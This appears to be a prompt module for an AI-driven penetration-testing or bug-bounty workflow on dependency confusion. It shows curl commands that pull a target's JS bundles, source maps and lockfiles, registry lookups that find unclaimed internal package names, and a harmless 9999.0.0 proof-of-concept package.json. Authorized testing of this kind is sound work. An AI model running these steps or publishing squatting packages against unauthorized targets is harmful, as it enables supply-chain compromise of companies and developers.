# Dependency Confusion & Supply Chain Attacks

## Trigger
Load when target's JS source, package.json, requirements.txt, Gemfile, pom.xml, or Dockerfile reveals internal/private package names (non-standard names, company-prefixed packages, internal naming conventions visible in error messages or source maps).

## Attack Concept
When a company uses a private internal package (e.g. @acme/auth-utils), an attacker can publish a higher-versioned public package with the same name.

## Phase 1: Internal Package Discovery
```bash
# From JS source/source maps
curl https://target.com/static/app.js | grep -E "require\(|import.*from" | grep -v node_modules
curl https://target.com/static/app.js.map

# From exposed package.json
curl https://target.com/package.json
curl https://target.com/yarn.lock

# Look for patterns:
# @company/internal-lib, company-core-utils, internal-payments
```

## Phase 2: Validation
```bash
# Check if package exists on public registry
npm info @company/internal-lib  # 404 = vulnerable
pip index versions company-internal-pkg
```

## Phase 3: Responsible Disclosure Proof
```json
{
  "name": "@company/internal-lib",
  "version": "9999.0.0",
  "description": "SECURITY RESEARCH - DO NOT USE",
  "scripts": {"install": "node -e \"console.log('Dependency confusion PoC')\""}
}
```

## Severity Matrix
| Scenario | Severity |
|---|---|
| Package executes in CI/CD -> secrets stolen | Critical |
| Package executes in production build | Critical |
| Package installs on dev machines | High |
| Package exists but no install confirmed | Medium |

## Tools
```bash
confused        # Dependency confusion scanner
depscan         # Deep dependency analysis
npm audit       # Node.js dependency audit
```
